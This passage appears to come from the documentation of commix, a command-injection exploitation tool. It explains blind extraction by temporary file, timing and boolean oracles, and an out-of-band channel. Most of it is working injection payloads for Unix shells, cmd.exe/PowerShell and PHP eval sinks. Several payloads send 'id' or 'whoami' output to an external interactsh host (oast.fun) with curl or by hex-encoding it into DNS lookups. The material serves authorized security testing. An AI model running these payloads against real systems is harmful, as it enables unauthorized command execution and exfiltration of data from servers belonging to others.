pages, instead of paying a delay per candidate value. Two payloads are asked once, during
confirmation: one that reads the file and asks a question that holds, one that asks the same
question in reverse. Where the target's pages already tell those two apart the way boolean-based
expects, extraction reads the file through that oracle instead of through delays, and `--threads`
speeds it up the same way it does for the boolean-based technique.

Where no such oracle can be calibrated - the two pages read the same, or the target answers noisily -
commix falls back to the delay-based reading described below, exactly as before.

> [!NOTE]
> - Tried on Windows targets too, read the way the boolean-based technique itself would read one -
>   through a calibrated PowerShell marker probe rather than a bare exit status, since cmd.exe hands
>   neither back to the page.
> - Tried against an evaluation sink (`--eval`) as well, through the same per-language grammar (`PHP`,
>   `Python`, `Ruby`, `JavaScript` or `PowerShell`) the language's own boolean-based technique already builds its
>   questions from.
> - Not tried with `--interpreter` set, the one restriction the boolean-based technique still places
>   on itself.
> - `-v1` reports which of the two actually read the file, so the mechanism behind a run's output is
>   never left for it to imply.

##### Example Payload

Calibration writes a marker of a known length, then asks the shell's own exit status whether the file
reads back to that length - the same yes/no the boolean-based technique asks, calibrated against a
question already known to hold and one already known not to:

```bash
;GHXP=$(echo GLQESS >/tmp/PAAOAV.txt);GHXP1=$(cat /tmp/PAAOAV.txt);[ 6 -eq ${#GHXP1} ];
```

Once that reads correctly both ways, extraction bisects the same file through the oracle - its
length, then each byte's ordinal:

```bash
;GHXP=$(cat /tmp/PAAOAV.txt);[ ${#GHXP} -ge 6 ];
;[ 98 -le $(printf '%d' "'$(cut -c1 /tmp/PAAOAV.txt)") ];
```

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/POST/blind.php" --data="addr=127.0.0.1" --technique=f --hostname -v1
```

```
[debug] Trying to calibrate a boolean-based oracle for the created file.
[debug] The created file is read via a calibrated boolean-based oracle.
```

Where none can be calibrated, the same run reports the fallback instead, and reads the file the
delay-based way described below:

```
[debug] Trying to calibrate a boolean-based oracle for the created file.
[debug] No oracle could be calibrated; trying time-based extraction.
```

##### Example Scenario

1. **Write output** to a random temp file:

```bash
; whoami > /tmp/X7s9o.txt
```

2. **Check the output length** via a time-based condition. Commix combines both steps into a single
payload:

```bash
127.0.0.1;FIRJ=$(echo KEATOU >/tmp/KTMUXL.txt);FIRJ=$(cat /tmp/KTMUXL.txt);FIRJ1=${#FIRJ};sleep $((5*(6==${FIRJ1})));
```

By adjusting the comparison and measuring delays, the contents are recovered
**character-by-character**, even when the file cannot be accessed directly.

##### Against an evaluation sink (`--eval`)

The same two steps, asked of the language instead of the shell - the write and the measurement
joined by the language's own concatenation operator, so both happen inside the one expression:

```php
test{${`echo KEATOU >/tmp/KTMUXL.txt`.sleep(5*(6==strlen(rtrim(`cat /tmp/KTMUXL.txt`, chr(10)))))}}
```

Because the language indexes the text itself, the file keeps the command's output as it was
written. Nothing rewrites it as a list of decimals first, and nothing on the target is asked for
beyond a redirect and a `cat`:

```php
test{${sleep(5*(76<=ord(substr(rtrim(`cat /tmp/KTMUXL.txt`, chr(10)),0,1))))}}
```

##### On Windows targets

The file cannot be read a character at a time by a shell built-in, so the output is stored **as one
decimal per character** and read back by number. One payload runs the command, writes the decimals,
and asks whether the count has reached the length being searched for:

```bash
127.0.0.1&for /f "tokens=* eol=" %i in ('cmd /c "powershell.exe -InputFormat none write-host ([int[]][char[]](([string](cmd /c whoami)).trim()))"') do powershell.exe Set-Content %temp%\OUT.txt '%i'&for /f "tokens=* eol=" %i in ('cmd /c "powershell.exe -InputFormat none write-host ([string](Get-Content %temp%\OUT.txt)).trim().split([char]32).length"') do cmd /c if %i GEQ 12 ping -n 6 127.0.0.1 >nul&rem 
```

Each character is then read off the same line by position, and compared numerically:

```bash
127.0.0.1&for /f "tokens=* eol=" %i in ('cmd /c "powershell.exe -InputFormat none write-host ([string](Get-Content %temp%\OUT.txt)).trim().split([char]32)[2]"') do cmd /c if %i GEQ 65 ping -n 6 127.0.0.1 >nul&rem 
```

Multi-line output is joined into one line first, so a single number describes its length however
many lines it came in, and the length and the characters counted off it always agree. The split is
written as `[char]32` rather than `" "`, so no quote of its own has to survive cmd.exe's quote
handling.

---

### Out-of-Band (OOB) Channel

This is not one of the four techniques above, and `--technique` does not select it - `o` is not
even in the set of letters that option accepts. Whether it runs is `--oob` alone to say, and it
runs *alongside* whichever technique letters were given, not in place of them: `--oob --technique=r`
still tries both results-based and out-of-band.

This method proves execution through a **channel other than the HTTP response**. The payload makes
the target contact a server commix is listening on, and the interaction that arrives is the proof.

Nothing has to be reflected in the response and no delay has to be measured, so it reaches injection
points that leave no trace at all - and unlike timing, it cannot be fooled by network jitter or a slow
backend. Either the interaction arrived or it did not.

The server behind the channel speaks the `interactsh` protocol. Left to itself commix registers
against the public `oast.fun`, and if that one does not answer, against five more public servers of
the same kind in turn (`oast.pro`, `oast.live`, `oast.site`, `oast.online`, `oast.me`) before giving
up - so a single server's outage or rate-limiting does not stop the channel from working at all.
`--oob-server` skips the pool entirely and registers against the one named instead, which is also
the only way to keep interaction metadata off a server you do not control.

#### Example Payload

```bash
127.0.0.1;curl -s https://7rnw6agt9u4zv3gncctpuei8nm3s5l7ub.oast.fun/QOMDZR$((5422%2B4480))QOMDZR;
```

Two things are being checked at once here.

The **hostname** carries a random token unique to this probe, so a whole boundary sweep can be sent
first and resolved by a single poll afterwards, rather than waiting on each payload in turn.

The **path** carries a sum for the target to work out. An interaction on its own only proves that
something reached the server - a filtering appliance that fetches URLs it finds in a parameter would
produce the same signal, and re-verifying with a fresh token would not tell the two apart. A shell
that really ran the command sends back `QOMDZR9902QOMDZR`; anything replaying the URL verbatim sends
the expression instead. The marker around the result keeps it from being confused with a number
occurring elsewhere in the request.

The sum is written the way the target's shell can work it out. A Unix-like one expands it inside the
argument, as above; cmd.exe expands no arithmetic there, so the sum is worked out first and the URL
is built around the result:

```bash
127.0.0.1&for /f "tokens=* eol=" %i in ('cmd /c "set /a 9851+5220"') do curl -s https://7rnw6agt9u4zv3gncctpuei8nm3s5l7ub.oast.fun/QOMDZR%iQOMDZR&rem 
```

PowerShell keeps the URL in single quotes, which cmd.exe passes through untouched, and concatenates
the sum outside them - nothing is expanded inside a single-quoted PowerShell string.

#### Reaching the server

Not every target has the same client, so commix tries them in turn. Both kinds of channel are tried
on the boundary that works, and the one that carries output back whole is preferred:

| Client | Unix-like | Windows | Detects | Sends output back |
|---|---|---|---|---|
| `curl` | yes | yes, in System32 since Windows 10 1803 | yes | yes, byte for byte from stdin |
| `wget` | yes | no | yes | yes, though trailing newlines are lost and the size is bound by `ARG_MAX` |
| `python` | yes, tried first with `--interpreter=python` | no | yes | yes |
| name lookup (DNS) | yes | yes | yes | yes, hex-encoded across DNS labels |
| `powershell` | no | yes | yes | yes |

`certutil` is deliberately absent: it blocks for over a minute per request, and a sweep of those
would tie up the target's worker pool.

The name lookup is what a target with no HTTP client at all still answers with, and it is often the
only thing an egress filter lets past. On Unix-like systems `nslookup` is part of an optional package,
so the payload asks `getent hosts`, `host` and `ping -c1` after it, chained on the separator being
tested rather than on one of their own, and whichever of them exists does the lookup; on Windows
`nslookup` is always there, but not necessarily left alone, so `Resolve-DnsName` (run through
`powershell.exe`) follows it for the rare host where `nslookup` itself is blocked or removed.

A DNS query carries no path, so the sum a payload asks the target to work out cannot travel with it.
A point confirmed that way therefore rests on the interaction alone - and commix names the channel a
finding came back over, e.g. `out-of-band (over DNS) blind technique`.

Where the shell chains nothing - `;` on Windows, which cmd.exe reads as an argument separator - an
HTTP client of ours never runs, so only the name lookup is sent there. It can still betray the point
through the target's *own* command taking the payload as another argument, and commix keeps such a
finding while going on to look for a boundary that can actually be run through.

`--oob-transport` pins the client, and `--oob-scheme` the scheme its URL uses; see the [[Usage]] page.

#### Recovering output

Where the target has an HTTP client, command output returns over the same channel, in **one
request**, byte for byte:

```bash
127.0.0.1;(id)|curl -s --data-binary @- https://7rnw6agt9u4zv3gncctpuei8nm3s5l7ub.oast.fun/;
```

Where only name resolution leaves the host, the output travels **in the query names themselves**. It
is hex-encoded (a DNS label holds letters, digits and hyphens only), cut into 60-character chunks,
and each chunk is asked for as `<index>.<chunk>.<payload host>`, so the pieces can be put back in
order. A resolver is free to change the case of what it forwards, which hex survives.

Like every other payload, this one uses **only the separator under test**. Where that separator ends
a statement, the chunks go out from a loop, which knows how many there are and says so in every
label:

```bash
127.0.0.1;VARR=$( (id)|od -An -v -tx1|tr -d ' \n');t=$(( (${#VARR} + 59) / 60 ));i=1;n=1;r(){ nslookup $1;getent hosts $1;host $1;ping -c1 $1;};while [ $i -le ${#VARR} ];do r $n-$t.$(echo $VARR|cut -c$i-$((i+59))).7rnw6agt9u4zv3gncctpuei8nm3s5l7ub.oast.fun;i=$((i+60));n=$((n+1));done;
```

Where it does not - `&`, `&&`, `|`, `||` - there is no second statement to write, so the whole thing
is one pipeline instead: `fold` cuts the chunks, `cat -n` numbers them, and the tab it numbers with
becomes the label separator:

```bash
127.0.0.1&(id)|od -An -v -tx1|tr -d ' \n'|fold -w60|cat -n|tr -d ' '|tr '\t' '.'|xargs -I{} env H=7rnw6agt9u4zv3gncctpuei8nm3s5l7ub.oast.fun sh -c 'nslookup $0.$H&getent hosts $0.$H&host $0.$H&ping -c1 $0.$H' {}&
```

Only the first of the two can count its own chunks, so only its labels carry a total, as
`<index>-<total>`. Where a total arrives, the retrieval stops the moment that many chunks are in;
where none does, it stops once a poll brings nothing new. Either way a break in the numbering is
what says a chunk never arrived, and the output is reported as incomplete rather than returned as
though it were whole.

The name travels through the environment and the chunk as an argument because a BSD `xargs` refuses
to build a replaced argument longer than 255 bytes, which the lookup chain alone exceeds. This form
carries no total, so the reading end waits out its window and reassembles what arrived.

On a Windows one, where PowerShell does the encoding and the loop:

```bash
127.0.0.1&powershell.exe -InputFormat none -Command $h=[BitConverter]::ToString([Text.Encoding]::UTF8.GetBytes(([string](cmd /c whoami)).Trim())).Replace('-','');$t=[int][Math]::Ceiling($h.Length/60);$i=0;while($i -lt $h.Length){$c=$h.Substring($i,[Math]::Min(60,$h.Length-$i));nslookup ([string]([int]($i/60)+1)+'-'+[string]$t+'.'+$c+'.7rnw6agt9u4zv3gncctpuei8nm3s5l7ub.oast.fun');$i+=60}&rem 
```

Either way this is the practical difference from the time-based technique, which spends several
requests per character and cannot preserve the original formatting - a short command's output comes
back in one or two requests, and `--os-shell` is usable over DNS alone.

---

### Recovering output from time-related techniques

Both the time-based and the temporary-directory file-based techniques recover output one character at
a time through response delays. Because every character costs several requests, commix does not walk
the candidate values one by one:

- **The output length is found by binary search**, between the minimum and maximum lengths, instead of
  being counted upwards.
- **Each character is found by binary search** over the candidate set, rather than by testing every
  value in it.
- **The candidate set narrows as it goes.** Once enough characters have been resolved, the observed
  set is reused for the remaining positions, with the full range kept as a fallback.
- **The most frequent characters seen so far are probed directly first.** A skewed output resolves
  many positions in a couple of requests, before any bisection is needed.
- **Resolved values are re-verified.** The length and each boundary decision are confirmed
  independently, so a single slow or noisy response cannot steer the result.

With `--threads`, several positions are resolved at the same time; each individual position is still
resolved serially. A position that never produces a delay is reported as missing rather than guessed,
and the number of such positions is stated alongside the retrieved output.

---

### Windows and Unix-like targets at a glance

| | Unix-like target | Windows target |
|---|---|---|
| Separators tried | `;` `&` `&&` `\|` `\|\|` newline | `&` `&&` `\|` `\|\|` and the empty one - cmd.exe chains on nothing else |
| Boolean-based technique | `;` `&&` `\|` newline - the test's own exit status where the page carries one, otherwise a marker printed only where it holds | `&` `&&` `\|` `\|\|`, printing a marker from `for /f … if` - no exit status reaches the page |
| Marker printing | `echo TAG` | `for /f … do @<nul set /p=TAG%i…`, which writes no trailing newline |
| Arithmetic in the payload | `$((a+b))` inline | `set /a`, read out of a `for /f` loop |
| Delay | `sleep N`, multiplied by the comparison | `cmd /c if %i == …` then `ping -n N 127.0.0.1 >nul` |
| Length comparison | `[ n -le $len ]` | `if %i GEQ n` |
| Character comparison | `printf '%d'` on the character, brought back into the range a byte has - or `od -A n -t u1` where the separator is a pipe and no variable survives to hold it | UTF-8 byte values read via `[Text.Encoding]::UTF8.GetBytes()` in PowerShell, compared numerically |
| Writing a file | `>` redirection | `powershell.exe Set-Content`, or `>` for command output |
| Stored output for a temporary file | the text itself, indexed by byte with `awk` across the whole of it - a newline is a position like any other | one decimal per character, read by position |
| Trailing junk from the application | ` #` ends the payload | `&rem ` ends the payload |
| Out-of-band clients | `curl`, `wget`, `python`, name lookup | `curl.exe`, name lookup, `powershell` |
| Out-of-band output | request body, or DNS labels | the same, with PowerShell doing the encoding |
| Alternative interpreter | `--interpreter=python` uses `python3` | uses `python.exe`, path configurable |

---
